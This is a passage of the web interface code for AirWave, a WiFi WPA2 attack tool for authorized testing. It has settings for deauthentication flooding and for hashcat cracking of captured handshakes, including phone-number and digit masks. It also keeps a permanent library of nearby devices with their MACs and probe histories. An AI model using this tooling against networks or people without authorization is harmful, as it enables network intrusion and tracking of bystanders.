        <span id="lib-updated" style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;">永久保存 · 按 BSSID 查询</span>
      </div>
      <div style="display:flex;gap:10px;flex-wrap:wrap;align-items:center;margin-bottom:14px;">
        <input id="lib-q" placeholder="输入 BSSID 或 SSID，例如 9C:9D:7E:7D:70:E3" style="flex:1;min-width:220px;padding:10px 12px;background:var(--bg2);border:1px solid var(--border);border-radius:8px;color:var(--text);font-family:var(--font-code);">
        <button class="btn btn-primary" onclick="loadLibrary()">查询</button>
        <button class="btn btn-ghost" onclick="exportLibrary()">导出库</button>
        <button class="btn btn-ghost" onclick="document.getElementById('lib-file').click()">导入别人的库</button>
        <input type="file" id="lib-file" accept=".json,application/json" style="display:none" onchange="importLibrary(this)">
      </div>
      <div id="lib-status" style="font-size:12px;color:var(--text2);margin-bottom:10px;"></div>
      <div id="lib-viewbar" style="display:flex;gap:6px;flex-wrap:wrap;align-items:center;margin-bottom:10px;">
        <span style="font-size:11px;color:var(--text3);">视图</span>
        <button id="lib-view-cards" class="btn btn-sm btn-primary" onclick="setLibView('cards')">热点视图</button>
        <button id="lib-view-topo" class="btn btn-sm btn-ghost" onclick="setLibView('topology')">设备拓扑</button>
        <button id="lib-view-overview" class="btn btn-sm btn-ghost" onclick="setLibView('overview')">总览Venn</button>
        <span style="margin-left:auto;font-size:11px;color:var(--text3);">信号
          <span style="color:#22c55e;">● 强 ≥-55</span>
          <span style="color:#eab308;margin-left:6px;">● 普通 -55~-70</span>
          <span style="color:#ef4444;margin-left:6px;">● 弱 -70~-85</span>
          <span style="color:#6b7280;margin-left:6px;">● 很弱 &lt;-85</span>
        </span>
      </div>
      <div id="topo-modebar" style="display:none;gap:6px;flex-wrap:wrap;align-items:center;margin-bottom:12px;">
        <span style="font-size:11px;color:var(--text3);">拓扑视角</span>
        <button id="topo-mode-ap" class="btn btn-sm btn-ghost" onclick="setTopoMode('ap')">热点为中心</button>
        <button id="topo-mode-device" class="btn btn-sm btn-ghost" onclick="setTopoMode('device')">设备为中心</button>
      </div>
      <div id="lib-sortbar" style="display:flex;gap:6px;flex-wrap:wrap;align-items:center;margin-bottom:12px;">
        <span style="font-size:11px;color:var(--text3);">排序</span>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="first_seen" data-label="首次发现" onclick="setLibSort('first_seen')">首次发现</button>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="last_seen" data-label="最近发现" onclick="setLibSort('last_seen')">最近发现</button>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="scan_count" data-label="扫描次数" onclick="setLibSort('scan_count')">扫描次数</button>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="best_rssi" data-label="信号强度" onclick="setLibSort('best_rssi')">信号强度</button>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="auth_mode" data-label="加密方式" onclick="setLibSort('auth_mode')">加密方式</button>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="client_count" data-label="在线用户数" onclick="setLibSort('client_count')">在线用户数</button>
      </div>
      <div id="lib-list"></div>
    </div>
    <div class="card">
      <div class="card-title">
        <span>设备档案</span>
        <span id="lib-device-count" style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;">0 台</span>
      </div>
      <div style="display:flex;gap:6px;flex-wrap:wrap;align-items:center;margin-bottom:10px;">
        <button id="lib-dev-un" class="btn btn-sm btn-primary" onclick="setLibDeviceFilter('unassociated')">只看未关联</button>
        <button id="lib-dev-all" class="btn btn-sm btn-ghost" onclick="setLibDeviceFilter('all')">显示全部设备</button>
        <span style="font-size:11px;color:var(--text3);">点击 MAC 或「档案」查看当前连接与 Probe 历史</span>
      </div>
      <div class="detail-note warn" style="margin-bottom:10px;">
        Probe 历史里的 SSID 是设备主动寻找过的网络，<b>不代表当前连接</b>；当前连接状态单独标在每台设备上。
      </div>
      <div id="lib-device-list"></div>
    </div>
  </div>

  <!-- 配置面板 -->
  <div id="panel-config" class="panel">
    <div class="card">
      <div class="card-title">Windows 计算节点配置</div>
      <div class="form-grid">
        <div class="form-group">
          <label>Windows IP / 主机名</label>
          <input id="cfg-host" placeholder="192.168.1.100">
        </div>
        <div class="form-group">
          <label>SSH 端口</label>
          <input id="cfg-port" type="number" value="22">
        </div>
        <div class="form-group">
          <label>Windows 用户名</label>
          <input id="cfg-user" placeholder="Administrator">
        </div>
        <div class="form-group">
          <label>Windows 密码（留空则用免密登录）</label>
          <input id="cfg-password" type="password" placeholder="密码">
        </div>
        <div class="form-group">
          <label>Hashcat 路径</label>
          <input id="cfg-hashcat" placeholder="C:\hashcat-6.2.6\hashcat.exe">
        </div>
      </div>
    </div>
    <div class="card">
      <div class="card-title">攻击参数</div>
      <div class="form-grid">
        <div class="form-group">
          <label>扫描时长（秒）</label>
          <input id="cfg-scan" type="number" value="20">
        </div>
        <div class="form-row">
          <label>实时刷新间隔（秒）</label>
          <input id="cfg-refresh" type="number" value="2" min="1" max="10">
        </div>
        <div class="form-row">
          <label>持续扫描（不自动停止）</label>
          <label style="display:flex;align-items:center;gap:8px;cursor:pointer;">
            <input type="checkbox" id="cfg-continuous" style="width:auto;">
            <span style="font-size:12px;color:var(--text2);">开启后扫描持续运行，手动停止</span>
          </label>
        </div>
        <div class="form-group">
          <label>Deauth 轮数</label>
          <input id="cfg-rounds" type="number" value="3">
        </div>
        <div class="form-group">
          <label>每轮 Deauth 帧数</label>
          <input id="cfg-frames" type="number" value="10">
        </div>
        <div class="form-group">
          <label>每轮等待时间（秒）</label>
          <input id="cfg-wait" type="number" value="18">
        </div>
      </div>
    </div>
    <div class="card">
      <div class="card-title">Hashcat 参数</div>
      <div class="form-grid">
        <div class="form-group">
          <label>哈希模式</label>
          <input id="cfg-mode" value="22000">
        </div>
        <div class="form-group">
          <label>掩码预设</label>
          <select id="cfg-mask-preset" onchange="applyMaskPreset()">
            <option value="">自定义</option>
            <option value="?d?d?d?d?d?d?d?d">8位纯数字</option>
            <option value="?l?l?l?l?l?l?l?l">8位小写字母</option>
            <option value="?l?l?l?l?l?l?l?d">8位小写+数字</option>
            <option value="?u?l?l?l?l?l?l?d">8位首大写+小写+数字</option>
            <option value="?h?h?h?h?h?h?h?h">8位十六进制</option>
            <option value="1?d?d?d?d?d?d?d?d?d?d">手机号 11 位</option>
          </select>
        </div>
        <div class="form-group">
          <label>掩码</label>
          <input id="cfg-mask" value="?d?d?d?d?d?d?d?d">
        </div>
        <div class="form-group">
          <label>负载类型 (-w)</label>
          <select id="cfg-workload">
            <option value="1">1 低</option>
            <option value="2">2 经济</option>
            <option value="3">3 默认</option>
            <option value="4">4 极限</option>
          </select>
        </div>
        <div class="form-group">
          <label>设备类型 (-D)</label>
          <select id="cfg-device">
            <option value="1">1 CPU</option>
            <option value="2">2 GPU (CUDA)</option>
            <option value="3">3 GPU (OpenCL)</option>
            <option value="0">0 自动</option>
          </select>
        </div>
        <div class="form-group">
          <label>字典目录（留空则用 hashcat 同级 wordlists）</label>
          <input id="cfg-wordlist" placeholder="C:\...\hashcat-6.2.6\wordlists">
        </div>
        <div class="form-group">
          <label>--force</label>
          <label style="display:flex;align-items:center;gap:8px;cursor:pointer;padding-top:6px;">
            <input type="checkbox" id="cfg-force" style="width:auto;">
            <span style="font-size:12px;color:var(--text2);">SSH 非交互会话下忽略告警</span>
          </label>
        </div>
      </div>
      <div style="margin-top:16px; display:flex; gap:12px; align-items:center; flex-wrap:wrap;">
        <button class="btn btn-primary" onclick="saveConfig()">保存配置</button>
        <button id="test-btn" class="btn btn-ghost" onclick="testWorker()">测试连接</button>
        <span id="cfg-saved" style="color:var(--green); font-size:13px; display:none;">已保存 ✓</span>
      </div>
      <div id="test-result" style="margin-top:16px; display:none;">
        <div id="test-status" class="status-box"></div>
        <div id="test-steps" style="margin-top:12px;"></div>
      </div>
    </div>
  </div>

  <!-- 关于面板 -->
  <div id="panel-about" class="panel">
    <div class="card">
      <div class="card-title"><span>关于 AirWave</span></div>
      <div style="font-size:14px; line-height:2.2;">
        <div>版本：<span style="color:var(--accent); font-family:var(--font-code);">v0.6.10</span></div>
        <div>邮箱：<a href="mailto:806414615@qq.com" style="color:var(--accent); text-decoration:none;">806414615@qq.com</a></div>
        <div>网站：<a href="https://github.com/proapgandistic/AirWave" target="_blank" style="color:var(--accent); text-decoration:none;">https://github.com/proapgandistic/AirWave</a></div>
        <div>相关项目：<a href="https://github.com/proapgandistic/PiSubGhz" target="_blank" style="color:var(--accent); text-decoration:none;">PiSubGhz</a>（树莓派 Sub-GHz 工具）</div>
      </div>
      <div style="margin-top:18px; padding-top:14px; border-top:1px solid var(--border); color:var(--text2); font-size:12px; line-height:1.9;">
        WiFi WPA2 安全测试自动化工具<br>
        Kali 树莓派抓包 + Windows GPU 破解<br>
        仅供学习与授权测试使用
      </div>
    </div>
  </div>

</div>

<div id="device-modal" class="modal-overlay" onclick="closeDeviceModal(event)">
  <div class="modal-card" onclick="event.stopPropagation()">
    <div class="modal-head">
      <div>
        <div class="modal-title">设备档案</div>
        <div id="device-modal-sub" style="font-size:11px;color:var(--text3);margin-top:3px;"></div>
      </div>
      <button class="modal-close" onclick="closeDeviceModal()" aria-label="关闭">×</button>
    </div>
    <div id="device-modal-body"></div>
  </div>
</div>

<div class="footer">AirWave v0.6.10 · 仅供学习与授权测试使用</div>

<script>
let currentTarget = null;
let scanPoller = null;
let scanStartedAtFloor = 0;
let sortField = 'power';
let sortDir = 'desc';
let openDetailBssid = null;
let lastSortedBssids = [];
let attackPoller = null;

function switchTab(name) {
  document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
  document.querySelectorAll('.panel').forEach(p => p.classList.remove('active'));
  event.target.classList.add('active');
  document.getElementById('panel-' + name).classList.add('active');
  if (name === 'known') loadKnown();
  if (name === 'library') loadLibrary();
  if (name === 'assets') loadAssets();
  if (name === 'config') loadConfig();
}

// ---- 扫描 ----
let isScanning = false;
let scanContinuous = false;
let scanStopping = false;

async function toggleScan() {
  if (scanStopping) {
    toast('上一次扫描正在做最终保存，请稍等', 'warn');
    return;
  }
  if (isScanning) {
    await stopScan();
  } else {
    await startScan(false);
  }
}

async function continueScan() {
  // 已经在持续扫描时，点“继续扫描”不应该重启一轮把列表重建
  if (isScanning && scanContinuous) {
    document.getElementById('scan-info').textContent = '持续扫描已经在运行，点“停止扫描”才会结束并做最终保存';
    return;
  }

  // 上一次刚点过停止，等最终保存落盘后再开新的一轮，避免两个 airodump 抢网卡
  if (scanStopping) {
    document.getElementById('scan-info').textContent = '等待上一次扫描做最终保存...';
    for (let i = 0; i < 30; i++) {
      await new Promise(r => setTimeout(r, 1000));
      try {
        const d = await (await fetch('/api/scan/status', {cache: 'no-store'})).json();
        if (d.status !== 'scanning' && d.status !== 'stopped') {
          scanStopping = false;
          scanStartedAtFloor = d.started_at_ts || 0;
          break;
        }
      } catch (e) {}
    }
    if (scanStopping) {
      toast('上一次扫描仍在收尾，请稍后再继续', 'warn');
      return;
    }
  }

  if (isScanning) {
    await stopScan();
    // 等上一轮真正退出，避免两个 airodump 抢同一块网卡
    for (let i = 0; i < 30; i++) {
      await new Promise(r => setTimeout(r, 1000));
      const d = await (await fetch('/api/scan/status', {cache: 'no-store'})).json();
      if (d.status !== 'scanning' && d.status !== 'stopped') {
        scanStartedAtFloor = d.started_at_ts || 0;
        break;
      }
    }
    scanStopping = false;
  }
  await startScan(true);
}

async function startScan(continuous) {
  isScanning = true;
  scanStopping = false;
  scanContinuous = continuous;
  const btn = document.getElementById('scan-btn');
  const cont = document.getElementById('scan-cont-btn');
  btn.disabled = false;
  btn.textContent = '停止扫描';
  btn.className = 'btn btn-danger';
  cont.disabled = true;
  document.getElementById('scan-info').textContent = continuous ? '持续扫描中（不停），每 15 秒自动保存；点「停止扫描」做最终保存' : '扫描一次，完成后自动写入资源库';
  document.getElementById('scan-status').className = 'status-box status-running';
  document.getElementById('scan-status').innerHTML = '<span class="spinner"></span> ' + (continuous ? '正在继续扫描（保留已有结果，每 15 秒自动保存）...' : '正在扫描周围 WiFi...');
  if (!continuous) {
    document.getElementById('ap-list').innerHTML = '';
    document.getElementById('unassoc-list').innerHTML = '<div class="empty-state" style="padding:24px;"><div>正在扫描...</div></div>';
    document.getElementById('unassoc-count').textContent = '0 台';
  }
  const dur = parseInt(document.getElementById('cfg-scan')?.value) || 45;
  try {
    const prev = await (await fetch('/api/scan/status', {cache: 'no-store'})).json();
    scanStartedAtFloor = prev.started_at || 0;
  } catch (e) { scanStartedAtFloor = 0; }
  const resp = await fetch('/api/scan/start', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({continuous: continuous ? true : false, duration: continuous ? 0 : dur})
  });
  const startData = await resp.json().catch(() => ({}));
  if (startData.scan_id) {
    document.getElementById('scan-status').innerHTML = '<span class="spinner"></span> 扫描 #' + startData.scan_id + ' 已启动，每 15 秒自动保存...';
  }
  if (scanPoller) clearInterval(scanPoller);
  scanPoller = setInterval(pollScan, 1000);
}

async function stopScan() {
  await fetch('/api/scan/stop', {method: 'POST'});
  isScanning = false;
  scanContinuous = false;
  scanStopping = true;
  const btn = document.getElementById('scan-btn');
  const cont = document.getElementById('scan-cont-btn');
  btn.disabled = false;
  btn.textContent = '扫描一次（45 秒）';
  btn.className = 'btn btn-primary';
  cont.disabled = false;
  document.getElementById('scan-info').textContent = '已停止，正在做最终保存并写入资源库...';
}

function toggleScanHistory() {
  const el = document.getElementById('scan-history');
  el.style.display = el.style.display === 'none' ? 'block' : 'none';
  if (el.style.display === 'block') loadScanHistory();
}

async function loadScanHistory() {
  try {
    const r = await fetch('/api/scans');
    const data = await r.json();
    const list = data.scans || [];
    document.getElementById('history-count').textContent = list.length;
    const container = document.getElementById('history-list');
    if (!list.length) {
      container.innerHTML = '<div style="color:var(--text3);font-size:12px;padding:8px 0;">暂无历史记录</div>';
      return;
    }
    let html = '';
    list.forEach(s => {
      const timeInfo = s.started_at ? s.started_at + ' ~ ' + (s.ended_at || '未结束') : s.timestamp;
      const idText = s.scan_id || '';
      let statusBadge = '<span class="badge" style="background:rgba(34,197,94,0.15);color:#4ade80;">已完成</span>';
      if (s.status === 'running') statusBadge = '<span class="badge" style="background:rgba(234,179,8,0.18);color:#facc15;">运行中</span>';
      else if (s.status === 'interrupted') statusBadge = '<span class="badge" style="background:rgba(239,68,68,0.16);color:#f87171;">中断 · 可加载</span>';
      else if (s.status === 'error') statusBadge = '<span class="badge" style="background:rgba(239,68,68,0.16);color:#f87171;">出错</span>';
      html += '<div style="display:flex;align-items:center;justify-content:space-between;padding:10px 14px;background:var(--bg2);border:1px solid var(--border);border-radius:8px;margin-bottom:8px;">'
        + '<div style="display:flex;align-items:center;gap:10px;flex-wrap:wrap;">'
        + '<span style="font-family:var(--font-code);font-size:12px;color:var(--text);">' + esc(timeInfo) + '</span>'
        + '<span class="badge badge-blue">' + s.ap_count + ' AP</span>'
        + '<span class="badge" style="background:rgba(34,197,94,0.15);color:#4ade80;font-size:10px;">' + (s.duration || 0) + ' 秒</span>'
        + statusBadge
        + (idText ? '<span style="font-family:var(--font-code);font-size:10px;color:var(--text3);">#' + esc(idText) + '</span>' : '')
        + '<span style="color:var(--text3);font-size:11px;">' + s.size_kb + 'KB</span>'
        + '</div>'
        + '<div style="display:flex;gap:8px;">'
        + (s.status === 'running' ? '<button class="btn btn-sm btn-ghost" disabled>运行中</button>' : '<button class="btn btn-sm btn-primary" onclick="loadScan(\'' + s.filename + '\')">加载</button>')
        + '<button class="btn btn-sm btn-ghost" onclick="deleteScan(\'' + s.filename + '\')" style="color:var(--red)">删除</button>'
        + '</div></div>';
    });
    container.innerHTML = html;
  } catch(e) {
    console.error('loadScanHistory error', e);
  }
}

async function loadScan(filename) {
  const r = await fetch('/api/scans/' + encodeURIComponent(filename));
  const data = await r.json();
  if (data.ok) {
    scanStartedAtFloor = 0;
    scanStopping = false;
    await pollScan();
    document.getElementById('scan-history').style.display = 'none';
  } else {
    alert('加载失败: ' + (data.error || ''));
  }
}

async function deleteScan(filename) {
  if (!confirm('确认删除这条历史记录？')) return;
  await fetch('/api/scans/' + encodeURIComponent(filename), {method: 'DELETE'});
  loadScanHistory();
}

async function pollScan() {
  const r = await fetch('/api/scan/status', {cache: 'no-store'});
  const data = await r.json();
  // 记录上一轮的 started_at 作为水位，丢弃更早的迟到/缓存响应
  if (scanStartedAtFloor && (data.started_at || 0) <= scanStartedAtFloor) return;
  if (data.status === 'scanning') {
    const elapsed = Math.floor((Date.now()/1000) - (data.started_at || Date.now()/1000));
    const apCount = data.aps ? data.aps.length : 0;
    const sid = data.scan_id ? ' · #' + data.scan_id : '';
    const saved = data.last_autosave_at ? ' · 自动保存 ' + data.last_autosave_at : '';
    document.getElementById('scan-info').textContent = '已扫描 ' + elapsed + ' 秒 / 发现 ' + apCount + ' 个 AP' + sid + saved + (data.continuous ? ' · 持续模式（每 15 秒覆盖保存，点停止做最终保存）' : '（实时刷新）');
    // 详情展开时不要重建整张表，否则轮询会把它关掉/跳走
    if (data.aps && data.aps.length && !openDetailBssid) renderAPs(data.aps);
    renderUnassociated(data.unassociated || []);
  } else if (data.status === 'done') {
    clearInterval(scanPoller);
    isScanning = false;
    scanContinuous = false;
    scanStopping = false;
    const btn = document.getElementById('scan-btn');
    btn.disabled = false;
    btn.textContent = '扫描一次（45 秒）';
    btn.className = 'btn btn-primary';
    const cont = document.getElementById('scan-cont-btn');
    if (cont) cont.disabled = false;
    renderAPs(data.aps);
    renderUnassociated(data.unassociated || []);
    if (data.source === 'loaded') {
      document.getElementById('scan-status').className = 'status-box status-success';
      document.getElementById('scan-status').innerHTML = '已加载历史扫描结果（' + (data.loaded_timestamp || '') + '），共 ' + data.aps.length + ' 个 AP';
    } else {
      document.getElementById('scan-status').className = 'status-box status-success';
      document.getElementById('scan-status').innerHTML = '扫描完成 #' + (data.scan_id || '') + '，共发现 ' + data.aps.length + ' 个 AP，已写入资源库并做最终保存';
    }
    document.getElementById('scan-info').textContent = '';
    loadScanHistory();
  } else if (data.status === 'error') {
    clearInterval(scanPoller);
    isScanning = false;
    scanContinuous = false;
    scanStopping = false;
    const btn = document.getElementById('scan-btn');
    btn.disabled = false;
    btn.textContent = '扫描一次（45 秒）';
    btn.className = 'btn btn-primary';
    const cont = document.getElementById('scan-cont-btn');
    if (cont) cont.disabled = false;
    document.getElementById('scan-status').className = 'status-box status-failed';
    document.getElementById('scan-status').textContent = '扫描失败 #' + (data.scan_id || '') + ': ' + (data.error || '');
    renderUnassociated([]);
    loadScanHistory();
  }
}

function fmtDur(sec) {
  sec = parseInt(sec) || 0;
  if (sec < 60) return sec + ' 秒';
  return Math.floor(sec / 60) + ' 分 ' + (sec % 60) + ' 秒';
}

function esc(s) {
  return String(s === null || s === undefined ? '' : s).replace(/[&<>"']/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
}

// ---- WiFi 资源库 ----
let libItems = [];
let libDevices = [];
let libDeviceFilter = 'unassociated';
let libSortField = 'last_seen';
let libSortDir = 'desc';
let libView = 'cards';
let topoMode = 'device';

function authRank(a) {
  const s = (a || '').toUpperCase();
  if (s.includes('WPA3')) return 5;
  if (s.includes('WPA2')) return 4;
  if (s.includes('WPA')) return 3;
  if (s.includes('WEP')) return 2;
  if (s.includes('OPEN') || s === '[OPEN]') return 1;
  return 0;
}

function libSortValue(it, f) {
  if (f === 'best_rssi') {
    const v = Number(it.best_rssi);
    return Number.isFinite(v) ? v : -999;
  }
  if (f === 'scan_count' || f === 'client_count') return Number(it[f]) || 0;
  if (f === 'auth_mode') return String(authRank(it.auth_mode)).padStart(2, '0') + ':' + (it.auth_mode || '');
  return String(it[f] || '');
}

function clientDetailTable(clients) {
  const rssiNum = v => (v === null || v === undefined || !Number.isFinite(Number(v))) ? -999 : Number(v);
  const list = [...clients].sort((a, b) => {
    const av = a.last_rssi !== undefined && a.last_rssi !== null ? a.last_rssi : a.power;
    const bv = b.last_rssi !== undefined && b.last_rssi !== null ? b.last_rssi : b.power;
    return rssiNum(bv) - rssiNum(av);
  });
  let rows = '';
  list.forEach(c => {
    const last = (c.last_rssi !== undefined && c.last_rssi !== null) ? c.last_rssi : c.power;
    const best = (c.best_rssi !== undefined && c.best_rssi !== null) ? c.best_rssi : last;
    const rssiColor = v => rssiTone(v);
    let probed = c.probed_essids;
    if (Array.isArray(probed)) probed = probed.join(', ');
    probed = probed || '—';
    const rand = c.is_random ? ' <span class="badge" style="background:rgba(250,204,21,0.15);color:#facc15;font-size:9px;padding:0 4px;">随机MAC</span>' : '';
    rows += '<tr>'
      + '<td style="font-family:var(--font-code);font-size:11px;white-space:nowrap;"><button class="link-btn" onclick="openDeviceDetail(\'' + esc(c.mac) + '\')">' + esc(c.mac) + '</button>' + rand + '</td>'
      + '<td>' + deviceTypeBadge(c) + '</td>'
      + '<td style="font-size:11px;color:var(--text2);max-width:150px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="' + esc(c.vendor || '') + '">' + esc(c.vendor || '未知') + '</td>'
      + '<td style="font-size:11px;white-space:nowrap;"><span style="color:' + rssiColor(best) + '">' + (best === null || best === undefined ? '—' : best) + '</span>'
      + ' / <span style="color:' + rssiColor(last) + '">' + (last === null || last === undefined ? '—' : last) + '</span> dBm</td>'
      + '<td style="font-size:11px;font-family:var(--font-code);">' + (c.packets || 0) + '</td>'
      + '<td style="font-size:11px;">' + (c.seen === undefined ? '—' : c.seen) + '</td>'
      + '<td style="font-size:10px;color:var(--text3);white-space:nowrap;">' + esc(c.sta_first_seen || c.first_seen || '—') + '</td>'
      + '<td style="font-size:10px;color:var(--text3);white-space:nowrap;">' + esc(c.sta_last_seen || c.last_seen || '—') + '</td>'
      + '<td><span class="badge badge-green" style="font-size:10px;">已关联</span></td>'
      + '<td style="font-size:10px;color:#fbbf24;max-width:220px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="' + esc(probed) + '">' + esc(probed) + '</td>'
      + '<td><button class="btn btn-sm btn-ghost" onclick="openDeviceDetail(\'' + esc(c.mac) + '\')">档案</button></td>'
      + '</tr>';
  });
  return '<div class="detail-note warn" style="margin-top:8px;">下表是<b>已关联到当前 AP</b> 的客户端；最后一列是它们主动寻找过的 SSID，<b>不是当前连接</b>。</div>'
    + '<div style="overflow-x:auto;margin-top:8px;">'
    + '<table style="margin:0;min-width:1080px;"><thead><tr>'
    + '<th>客户端 MAC</th><th>类型（推断）</th><th>厂商</th><th>信号 最强/最近</th><th>包数</th><th>观测</th><th>首次</th><th>最近</th><th>当前状态</th><th>Probe 历史（非当前连接）</th><th>档案</th>'
    + '</tr></thead><tbody>' + rows + '</tbody></table></div>';
}

async function loadLibrary() {
  const q = document.getElementById('lib-q').value.trim();
  const [r, devR] = await Promise.all([
    fetch('/api/library?q=' + encodeURIComponent(q), {cache: 'no-store'}),
    fetch('/api/devices?q=' + encodeURIComponent(q), {cache: 'no-store'})
  ]);
  const d = await r.json();
  const dev = await devR.json();
  libItems = d.items || [];
  libDevices = dev.items || [];
  document.getElementById('lib-updated').textContent = '永久保存 · 更新于 ' + (d.updated_at || '—');
  const base = q ? ('匹配 ' + libItems.length + ' 个 BSSID') : ('共 ' + libItems.length + ' 个 BSSID');
  document.getElementById('lib-status').textContent = base
    + ' · 设备档案 ' + libDevices.length + ' 台（未关联 '
    + libDevices.filter(x => (x.association || 'none') !== 'associated').length + ' 台）';
  renderLibrary();
  renderLibraryDevices();
}

function setLibSort(field) {
  if (libSortField === field) {
    libSortDir = libSortDir === 'desc' ? 'asc' : 'desc';
  } else {
    libSortField = field;
    libSortDir = 'desc';
  }
  renderLibrary();
}

function setLibView(view) {
  libView = view;
  renderLibrary();
}

function setTopoMode(mode) {
  topoMode = mode;
  renderTopology();
}

function setLibDeviceFilter(filter) {
  libDeviceFilter = filter;
  renderLibraryDevices();
}

function deviceTypeBadge(d) {
  // AP 的客户端表可能只带 MAC，没有类型字段；回查设备档案，避免显示成“未知”
  if (d && d.mac && !d.device_type_label) {
    const found = (libDevices || []).find(x => String(x.mac || '').toLowerCase() === String(d.mac).toLowerCase());
    if (found) d = found;
  }
  const label = (d && d.device_type_label) || '未知';
  const conf = Number((d && d.device_type_confidence) || 0);
  const pct = Math.round(conf * 100);
  const evidence = Array.isArray(d && d.device_type_evidence) ? d.device_type_evidence.join('；') : '';
  let bg = 'rgba(107,114,128,0.15)';
  let fg = '#9ca3af';
  if (conf >= 0.75) { bg = 'rgba(34,197,94,0.15)'; fg = '#22c55e'; }
  else if (conf >= 0.45) { bg = 'rgba(234,179,8,0.15)'; fg = '#eab308'; }
  const title = evidence ? ('推断依据：' + evidence) : '没有足够证据，标为未知';
  return '<span class="badge" style="background:' + bg + ';color:' + fg + ';font-size:10px;white-space:nowrap;" title="' + esc(title) + '">'
    + esc(label) + (conf > 0 ? ' ' + pct + '%' : '') + '</span>';
}

function renderLibraryDevices() {
  const unBtn = document.getElementById('lib-dev-un');
  const allBtn = document.getElementById('lib-dev-all');
  if (unBtn) unBtn.className = 'btn btn-sm ' + (libDeviceFilter === 'unassociated' ? 'btn-primary' : 'btn-ghost');
  if (allBtn) allBtn.className = 'btn btn-sm ' + (libDeviceFilter === 'all' ? 'btn-primary' : 'btn-ghost');
  const all = [...libDevices].sort((a, b) => String(b.last_seen || '') > String(a.last_seen || '') ? 1 : -1);
  const list = libDeviceFilter === 'unassociated'
    ? all.filter(d => (d.association || 'none') !== 'associated')
    : all;
  const countEl = document.getElementById('lib-device-count');
  if (countEl) countEl.textContent = list.length + ' 台' + (libDeviceFilter === 'unassociated' ? '未关联' : '');
  const box = document.getElementById('lib-device-list');
  if (!box) return;
  if (!list.length) {
    box.innerHTML = '<div class="empty-state" style="padding:24px;"><div class="icon">📡</div><div>没有符合当前筛选的设备档案，先继续扫描</div></div>';
    return;
  }
  let html = '<div style="overflow-x:auto;"><table style="min-width:1020px;"><thead><tr>'
    + '<th>设备 MAC</th><th>类型（推断）</th><th>当前状态</th><th>厂商</th><th>信号</th><th>包数</th><th>首次</th><th>最近</th><th>Probe 历史（非当前连接）</th><th>档案</th>'
    + '</tr></thead><tbody>';
  list.forEach(d => {
    const assoc = (d.association || 'none') === 'associated';
    const stateBadge = assoc
      ? '<span class="badge badge-green" style="font-size:10px;">已关联</span>'
      : '<span class="badge badge-yellow" style="font-size:10px;">未关联 / 探测中</span>';
    const ap = assoc
      ? esc((d.current_essid || '(隐藏 SSID)') + ' · ' + (d.current_bssid || ''))
      : '<span style="color:var(--text3);">当前没有连接任何 AP</span>';
    let probed = d.probed_essids;
    if (Array.isArray(probed)) probed = probed.join(', ');
    probed = probed || '—';
    const sig = d.best_rssi !== null && d.best_rssi !== undefined ? d.best_rssi : d.last_rssi;
    const rand = d.is_random ? ' <span class="badge badge-yellow" style="font-size:9px;">随机MAC</span>' : '';
    html += '<tr>'
      + '<td style="font-family:var(--font-code);font-size:11px;white-space:nowrap;"><button class="link-btn" onclick="openDeviceDetail(\'' + esc(d.mac) + '\')">' + esc(d.mac) + '</button>' + rand + '</td>'
      + '<td>' + deviceTypeBadge(d) + '</td>'
      + '<td style="font-size:11px;white-space:nowrap;">' + stateBadge + '<div style="font-size:10px;color:var(--text3);margin-top:3px;">' + ap + '</div></td>'
      + '<td style="font-size:11px;color:var(--text2);max-width:150px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;">' + esc(d.vendor || '未知') + '</td>'
      + '<td><span class="badge" style="background:' + rssiBg(sig) + ';color:' + rssiTone(sig) + ';font-size:10px;">' + (sig === null || sig === undefined ? '—' : sig) + ' dBm</span></td>'
      + '<td style="font-size:11px;font-family:var(--font-code);">' + (d.packets || 0) + '</td>'
      + '<td style="font-size:10px;color:var(--text3);white-space:nowrap;">' + esc(d.sta_first_seen || d.first_seen || '—') + '</td>'
      + '<td style="font-size:10px;color:var(--text3);white-space:nowrap;">' + esc(d.sta_last_seen || d.last_seen || '—') + '</td>'
      + '<td style="font-size:10px;color:#fbbf24;max-width:240px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="' + esc(probed) + '">' + esc(probed) + '</td>'
      + '<td><button class="btn btn-sm btn-ghost" onclick="openDeviceDetail(\'' + esc(d.mac) + '\')">档案</button></td>'
      + '</tr>';
  });
  box.innerHTML = html + '</tbody></table></div>';
}

function closeDeviceModal(event) {
  if (event && event.target && event.target.id !== 'device-modal') return;
  const m = document.getElementById('device-modal');
  if (m) m.classList.remove('open');
}

function openDeviceDetail(mac) {
  const m = document.getElementById('device-modal');
  const body = document.getElementById('device-modal-body');
  const sub = document.getElementById('device-modal-sub');
  if (!m || !body) return;
  const title = m.querySelector('.modal-title');
  if (title) title.textContent = '设备档案';
  m.classList.add('open');
  body.innerHTML = '<div style="color:var(--text2);padding:18px;">读取设备档案...</div>';
  fetch('/api/device?mac=' + encodeURIComponent(mac), {cache: 'no-store'})
    .then(r => {
      if (!r.ok) throw new Error('HTTP ' + r.status);
      return r.json();
    })
    .then(d => {
      if (!d.ok) {
        body.innerHTML = '<div class="detail-note warn">' + esc(d.error || '没有记录') + '</div>';
        return;
      }
      const dev = d.device || {};
      if (sub) sub.textContent = '数据来自永久资源库；当前状态与 Probe 历史分开显示';
      const assoc = (dev.association || 'none') === 'associated';
      const sig = dev.best_rssi !== null && dev.best_rssi !== undefined ? dev.best_rssi : dev.last_rssi;
      const stateBadge = assoc
        ? '<span class="badge badge-green">当前已关联</span>'
        : '<span class="badge badge-yellow">当前未关联（仅探测）</span>';
      const rand = dev.is_random ? ' <span class="badge badge-yellow" style="font-size:10px;">随机 MAC</span>' : '';
      const current = assoc
